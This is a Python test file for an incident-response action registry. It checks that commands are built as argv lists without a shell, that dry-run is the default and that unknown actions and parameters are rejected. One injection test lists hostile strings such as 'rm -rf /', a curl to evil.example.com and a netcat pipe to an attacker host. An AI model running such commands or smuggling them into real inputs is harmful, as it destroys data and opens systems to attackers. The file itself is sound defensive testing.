"""The action registry: the only code in the system that can run a command.

These tests are mostly about what the registry *refuses* to do.
"""

from __future__ import annotations

import pytest

from detection_engine.actions.registry import (
    ACTION_REGISTRY,
    ActionError,
    dry_run_enabled,
    execute_action,
    validate_parameters,
)


def test_registry_is_a_closed_set() -> None:
    """No registration hook, no dynamic discovery: the set of things this
    system can do is fixed at import time and reviewable at a glance."""
    assert set(ACTION_REGISTRY) == {
        "isolate_pod",
        "cordon_node",
        "revoke_iam_sessions",
        "disable_access_key",
        "restore_flow_logs",
        "revoke_security_group_egress",
    }


def test_unknown_action_is_rejected() -> None:
    with pytest.raises(ActionError, match="unknown action"):
        execute_action("rm_rf_everything", {})


@pytest.mark.parametrize(
    "injection",
    [
        "node1; rm -rf /",
        "node1 && curl evil.example.com",
        "$(whoami)",
        "`id`",
        "node1 | nc attacker 4444",
    ],
)
def test_parameters_cannot_become_additional_commands(injection: str) -> None:
    """Commands are argv lists passed without a shell, so shell
    metacharacters in a parameter stay inert data."""
    result = execute_action("cordon_node", {"node": injection})
    assert result.command == ["kubectl", "cordon", injection]
    assert len(result.command) == 3


def test_newlines_in_parameters_are_rejected() -> None:
    with pytest.raises(ActionError, match="must not contain newlines"):
        execute_action("cordon_node", {"node": "a\nb"})


def test_unknown_parameters_are_rejected_not_forwarded() -> None:
    with pytest.raises(ActionError, match="unknown parameter"):
        execute_action("cordon_node", {"node": "n1", "sneaky": "value"})


def test_missing_required_parameters_are_rejected() -> None:
    with pytest.raises(ActionError, match="missing required parameter"):
        execute_action("isolate_pod", {"namespace": "default"})


def test_optional_parameters_may_be_omitted() -> None:
    result = execute_action("restore_flow_logs", {"vpc_id": "vpc-1"})
    assert "/aws/vpc/flowlogs" in result.command


def test_dry_run_is_the_default(monkeypatch) -> None:
    """Opt-in execution, not opt-out: a demo must not be able to delete
    things in a real account because someone forgot a flag."""
    monkeypatch.delenv("ACTIONS_DRY_RUN", raising=False)
    assert dry_run_enabled() is True

    result = execute_action("disable_access_key", {"user": "u", "access_key_id": "AKIA1"})
    assert result.dry_run is True
    assert result.output.startswith("DRY RUN")


def test_dry_run_can_be_disabled_explicitly(monkeypatch) -> None:
    monkeypatch.setenv("ACTIONS_DRY_RUN", "false")
    assert dry_run_enabled() is False


def test_live_mode_reports_a_missing_binary_instead_of_raising(monkeypatch) -> None:
    monkeypatch.setenv("ACTIONS_DRY_RUN", "false")
    monkeypatch.setattr("detection_engine.actions.registry.shutil.which", lambda _: None)

    result = execute_action("cordon_node", {"node": "n1"})
    assert result.succeeded is False
    assert "not installed" in result.output


def test_isolating_a_pod_labels_rather_than_deletes_it() -> None:
    """Deleting the pod destroys the evidence. The documented containment
    step is isolation, and the command must match the documentation."""
    result = execute_action("isolate_pod", {"namespace": "payments", "pod": "evil"})
    assert "delete" not in result.command
    assert result.command[:3] == ["kubectl", "label", "pod"]
    assert "quarantine=true" in result.command


def test_destructive_actions_are_flagged() -> None:
    """The flag drives both the UI warning and the role check in the API."""
    assert ACTION_REGISTRY["disable_access_key"].destructive is True
    assert ACTION_REGISTRY["revoke_security_group_egress"].destructive is True
    assert ACTION_REGISTRY["isolate_pod"].destructive is False


def test_every_action_declares_its_parameters_and_phase() -> None:
    for action in ACTION_REGISTRY.values():
        assert action.title and action.description
        assert action.phase is not None
        for parameter in action.parameters:
            assert parameter.description, f"{action.name}.{parameter.name} needs a description"


def test_no_action_builds_a_shell_string() -> None:
    """Every handler must return argv. A single string would reintroduce
    the injection surface the list form removes."""
    for action in ACTION_REGISTRY.values():
        params = {p.name: "x" for p in action.parameters}
        command = action.build_command(params)
        assert isinstance(command, list)
        assert all(isinstance(part, str) for part in command)


def test_validate_parameters_strips_whitespace() -> None:
    cleaned = validate_parameters(ACTION_REGISTRY["cordon_node"], {"node": "  n1  "})
    assert cleaned == {"node": "n1"}
